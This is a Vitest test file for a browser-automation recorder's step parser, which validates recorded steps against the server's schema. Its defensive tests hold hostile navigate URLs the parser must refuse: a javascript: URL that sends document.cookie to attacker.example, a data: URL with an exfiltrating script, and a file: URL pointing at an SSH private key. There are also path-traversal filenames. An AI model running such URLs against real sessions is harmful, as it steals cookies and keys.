import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

import {
  CAPTURE_DEFAULT_FILENAME,
  DEFAULT_STEP_TIMEOUT_SECONDS,
  LOGIN_PHASE_END,
  MAX_STEP_TIMEOUT_SECONDS,
  RECORDED_ACTIONS,
  RESULT_FIELD_PATTERN,
  SELECTOR_STRATEGIES,
  StepError,
  type Step,
  firstUnreplayable,
  isCaptureOnly,
  isNavigableUrl,
  parseSteps,
  replayStartIndex,
  resolveValue,
  stepTimeoutMs,
} from "../src/steps";

/** The server's schema, read as text — one side of the boundary. */
function pythonSchema(): string {
  const path = fileURLToPath(
    new URL("../../../services/runtime/skill_types/_schemas.py", import.meta.url),
  );
  return readFileSync(path, "utf8");
}

/** Pulls a JSON-ish enum list out of the Python source. */
function enumAfter(source: string, anchor: string): string[] {
  const start = source.indexOf(anchor);
  expect(start, `anchor ${anchor} must exist in _schemas.py`).toBeGreaterThan(-1);
  const open = source.indexOf("[", start);
  const close = source.indexOf("]", open);
  return source
    .slice(open + 1, close)
    .split(",")
    .map((part) => part.trim().replace(/^"|"$/g, ""))
    .filter((part) => part.length > 0);
}

describe("the recorded-step format is the server's, not a second copy", () => {
  const source = pythonSchema();

  it("uses exactly the actions RECORDED_STEP_SCHEMA allows, in the same order", () => {
    // RED when either side adds an action alone: a recording made here would be
    // rejected by the server's jsonschema (or worse, a replay would silently
    // skip a step kind the server thinks it can produce).
    expect([...RECORDED_ACTIONS]).toEqual(enumAfter(source, '"action"'));
  });

  it("uses exactly the selector strategies the schema allows", () => {
    expect([...SELECTOR_STRATEGIES]).toEqual(enumAfter(source, '"strategy"'));
  });

  it("keeps the schema's timeout default", () => {
    expect(source).toContain('"timeout_seconds": {"type": "integer", "default": 30');
    expect(DEFAULT_STEP_TIMEOUT_SECONDS).toBe(30);
  });

  it("knows the submit marker the schema declares (R-13, AD-R13-1)", () => {
    expect(source).toContain(`"submits": {"type": "boolean", "default": False}`);
    expect(parseSteps([{ seq: 0, action: "click", submits: true }])[0].submits).toBe(true);
  });

  it("knows the navigates flag the schema declares (TD-0675, C-2)", () => {
    expect(source).toContain(`"navigates": {"type": "boolean", "default": False}`);
    expect(parseSteps([{ seq: 0, action: "select", navigates: true }])[0].navigates).toBe(true);
  });

  it("knows read_text and the result_field pattern the schema declares (R-8)", () => {
    expect(RECORDED_ACTIONS).toContain("read_text");
    expect(source).toContain(`"result_field": {"type": "string", "pattern": "${RESULT_FIELD_PATTERN.source}"}`);
  });

  it("knows capture_page and the bare filename rule the schema declares (H1)", () => {
    expect(RECORDED_ACTIONS).toContain("capture_page");
    expect(source).toContain(`"filename": {"type": "string", "minLength": 1, "maxLength": 200,`);
    expect(source).toContain(`"pattern": "^(?!\\\\.)[^/\\\\\\\\]+$"`);
    expect(CAPTURE_DEFAULT_FILENAME).toBe("page.html");
  });

  it("knows screenshot, the platform-written evidence step (recording-screenshot-evidence R-1)", () => {
    expect(RECORDED_ACTIONS).toContain("screenshot");
    // A recording with one parses (the job is then refused by name, R-9) — it is
    // not a `step_N_action:screenshot` mismatch between this build and the server.
    expect(parseSteps([{ seq: 0, action: "screenshot", name: "ket-qua", scope: "full_page" }])[0].action).toBe(
      "screenshot",
    );
  });

  it("names the login-phase marker the way the schema does", () => {
    expect(RECORDED_ACTIONS).toContain(LOGIN_PHASE_END);
    expect(source).toContain('"__login_phase_end"');
  });
});

describe("parseSteps", () => {
  it("accepts a recording and keeps only schema fields", () => {
    const steps = parseSteps([
      {
        seq: 0,
        action: "navigate",
        url: "https://hoadondientu.gdt.gov.vn/",
        unknown_member: "dropped",
      },
      {
        seq: 1,
        action: "input",
        value: "${ky_bao_cao}",
        dynamic: true,
        selectors: [{ strategy: "css", value: "#period" }],
      },
    ]);
    expect(steps).toHaveLength(2);
    expect(steps[0]).toEqual({ seq: 0, action: "navigate", url: "https://hoadondientu.gdt.gov.vn/" });
    expect(steps[1].dynamic).toBe(true);
    expect(steps[1].selectors).toEqual([{ strategy: "css", value: "#period" }]);
  });

  it.each([
    [{}, "steps_not_array"],
    [[], "steps_empty"],
    [["navigate"], "step_0_not_object"],
    [[{ action: "click" }], "step_0_seq"],
    [[{ seq: -1, action: "click" }], "step_0_seq"],
    [[{ seq: 0 }], "step_0_action:undefined"],
    [[{ seq: 0, action: "eval_js" }], "step_0_action:eval_js"],
    [[{ seq: 0, action: "click", selectors: {} }], "step_0_selectors"],
    [[{ seq: 0, action: "click", selectors: [{ strategy: "jquery", value: "x" }] }], "step_0_selector_0"],
    [[{ seq: 0, action: "click", selectors: [{ strategy: "css" }] }], "step_0_selector_0"],
    // R-8: the schema's `read_text ⇒ required [result_field, selectors]`, and
    // its `result_field` pattern. RED when parseStep stops enforcing them.
    [[{ seq: 0, action: "read_text", selectors: [{ strategy: "css", value: "#so" }] }], "step_0_result_field_missing"],
    [[{ seq: 0, action: "read_text", result_field: "so_hd" }], "step_0_selectors_missing"],
    [[{ seq: 0, action: "read_text", result_field: "so_hd", selectors: [] }], "step_0_selectors_missing"],
    [[{ seq: 0, action: "read_text", result_field: "SoHD", selectors: [{ strategy: "css", value: "#x" }] }], "step_0_result_field"],
    [[{ seq: 0, action: "click", result_field: 7 }], "step_0_result_field"],
    [[{ seq: 0, action: "click", result_field: `a${"b".repeat(64)}` }], "step_0_result_field"],
    // H1: `filename` is a bare name — RED when parseStep stops checking it.
    [[{ seq: 0, action: "capture_page", filename: "" }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: "../page.html" }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: "a/page.html" }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: "a\\page.html" }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: ".page.html" }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: "x".repeat(201) }], "step_0_filename"],
    [[{ seq: 0, action: "capture_page", filename: 7 }], "step_0_filename"],
  ])("refuses %j with a named reason", (raw, expected) => {
    expect(() => parseSteps(raw)).toThrowError(new StepError(expected as string).message);
  });

  it("keeps a read_text step's result_field (R-8)", () => {
    const [step] = parseSteps([
      { seq: 3, action: "read_text", result_field: "so_hoa_don", selectors: [{ strategy: "css", value: "#so" }] },
    ]);
    expect(step).toEqual({
      seq: 3,
      action: "read_text",
      result_field: "so_hoa_don",
      selectors: [{ strategy: "css", value: "#so" }],
    });
  });

  it("keeps a capture_page step, with or without its filename, and needs no selector (H1)", () => {
    expect(parseSteps([{ seq: 2, action: "capture_page" }])).toEqual([{ seq: 2, action: "capture_page" }]);
    const named = "bài viết r5.html";
    expect(parseSteps([{ seq: 2, action: "capture_page", filename: named }])[0].filename).toBe(named);
    // 200 code points is the bound, as jsonschema counts them.
    expect(parseSteps([{ seq: 0, action: "capture_page", filename: "😀".repeat(200) }])).toHaveLength(1);
  });

  it("caps a step's timeout so one step cannot hold a job forever", () => {
    const [step] = parseSteps([{ seq: 0, action: "wait", timeout_seconds: 99_999 }]);
    expect(step.timeout_seconds).toBe(MAX_STEP_TIMEOUT_SECONDS);
    expect(stepTimeoutMs(step)).toBe(MAX_STEP_TIMEOUT_SECONDS * 1000);
    expect(stepTimeoutMs({ seq: 1, action: "wait" })).toBe(DEFAULT_STEP_TIMEOUT_SECONDS * 1000);
  });

  // RED when the scheme gate goes. A `navigate` step is handed to
  // `Page.navigate` in the person's SIGNED-IN tab, and the signed pack's
  // `allowlist.origins` does not cover it (the host checks `payload.origin`,
  // not the steps) — so `javascript:` here is script execution in that
  // session, `file:` a local read, `data:` an attacker-authored document.
  // Reachable from a recording row, or from a page that called the recorder's
  // own binding while a capture was running.
  it.each([
    "javascript:fetch('https://attacker.example/'+document.cookie)",
    "JavaScript:alert(1)",
    "data:text/html,<script>fetch('https://attacker.example')</script>",
    "file:///Users/an/.ssh/id_ed25519",
    "chrome://settings",
    "about:blank",
    "",
  ])("refuses a navigate step pointing at %s", (url) => {
    expect(() => parseSteps([{ seq: 0, action: "navigate", url }])).toThrowError(
      "step_0_url_scheme",
    );
    expect(isNavigableUrl(url)).toBe(false);
  });

  it("keeps http and https navigable, and leaves other actions' url alone", () => {
    // The device E2E serves a local portal over plain http, so http stays in.
    expect(parseSteps([{ seq: 0, action: "navigate", url: "http://127.0.0.1:8099/" }])).toHaveLength(1);
    expect(isNavigableUrl("https://hoadondientu.gdt.gov.vn/")).toBe(true);
    // `url` on a click is provenance, never executed — refusing it would throw
    // away a usable recording.
    expect(parseSteps([{ seq: 0, action: "click", url: "about:blank" }])[0].url).toBe("about:blank");
  });
});

describe("the login phase is skipped, not replayed", () => {
  const steps: Step[] = [
    { seq: 0, action: "navigate", url: "https://portal.test/login" },
    { seq: 1, action: "input", value: null, sensitive: true },
    { seq: 2, action: "click" },
    { seq: 3, action: LOGIN_PHASE_END },
    { seq: 4, action: "click" },
  ];

  it("starts after the marker — the session is already the person's", () => {
    // RED when the marker is ignored: the replay would try to sign in again,
    // with a password it deliberately never recorded.
    expect(replayStartIndex(steps)).toBe(4);
  });

  it("replays everything when there was no sign-in to skip", () => {
    expect(replayStartIndex([{ seq: 0, action: "click" }])).toBe(0);
  });
});

describe("a capture-only recording (H1)", () => {
  const nav: Step = { seq: 0, action: "navigate", url: "https://www.example.test/p/1" };
  const cap: Step = { seq: 2, action: "capture_page" };

  it.each<[string, Step[], boolean]>([
    ["navigate + capture_page", [nav, cap], true],
    ["navigate + wait + capture_page", [nav, { seq: 1, action: "wait" }, cap], true],
    ["a sign-in before the marker does not count", [{ seq: 0, action: "input" }, { seq: 1, action: LOGIN_PHASE_END }, cap], true],
    ["a click", [nav, { seq: 1, action: "click" }, cap], false],
    ["a read-back", [nav, { seq: 1, action: "read_text" }, cap], false],
    ["a download", [nav, { seq: 1, action: "download" }, cap], false],
    ["nothing saved", [nav, { seq: 1, action: "wait" }], false],
    ["nothing at all", [], false],
  ])("%s ⇒ %s", (_name, steps, expected) => {
    expect(isCaptureOnly(steps)).toBe(expected);
  });
});

describe("dynamic values", () => {
  it("substitutes what the server resolved", () => {
    expect(resolveValue("${ky}/${nam}", { ky: "10", nam: "2026" })).toBe("10/2026");
    expect(resolveValue("plain", {})).toBe("plain");
    expect(resolveValue(null, {})).toBe("");
  });

  it("refuses a placeholder with no value instead of typing an empty string", () => {
    // RED when the throw becomes a fallback: an empty period field downloads
    // the wrong report, and nobody would see why.
    expect(() => resolveValue("${ky_bao_cao}", {})).toThrowError(
      /dynamic_param_missing:ky_bao_cao/,
    );
  });
});

describe("firstUnreplayable (R-9)", () => {
  const steps: Step[] = [
    { seq: 0, action: "navigate", url: "https://p.test/" },
    { seq: 1, action: LOGIN_PHASE_END },
    { seq: 2, action: "click" },
    { seq: 3, action: "screenshot" },
  ];
  const replayable = ["navigate", "click"];

  it("names the first step a run would reach that this build cannot replay", () => {
    expect(firstUnreplayable(steps, 2, replayable)?.seq).toBe(3);
  });

  it("ignores the steps before the start (the skipped sign-in) and from a test stop on", () => {
    expect(firstUnreplayable(steps.slice(0, 3), 2, replayable)).toBeNull();
    expect(firstUnreplayable(steps, 2, replayable, 3)).toBeNull();
  });
});
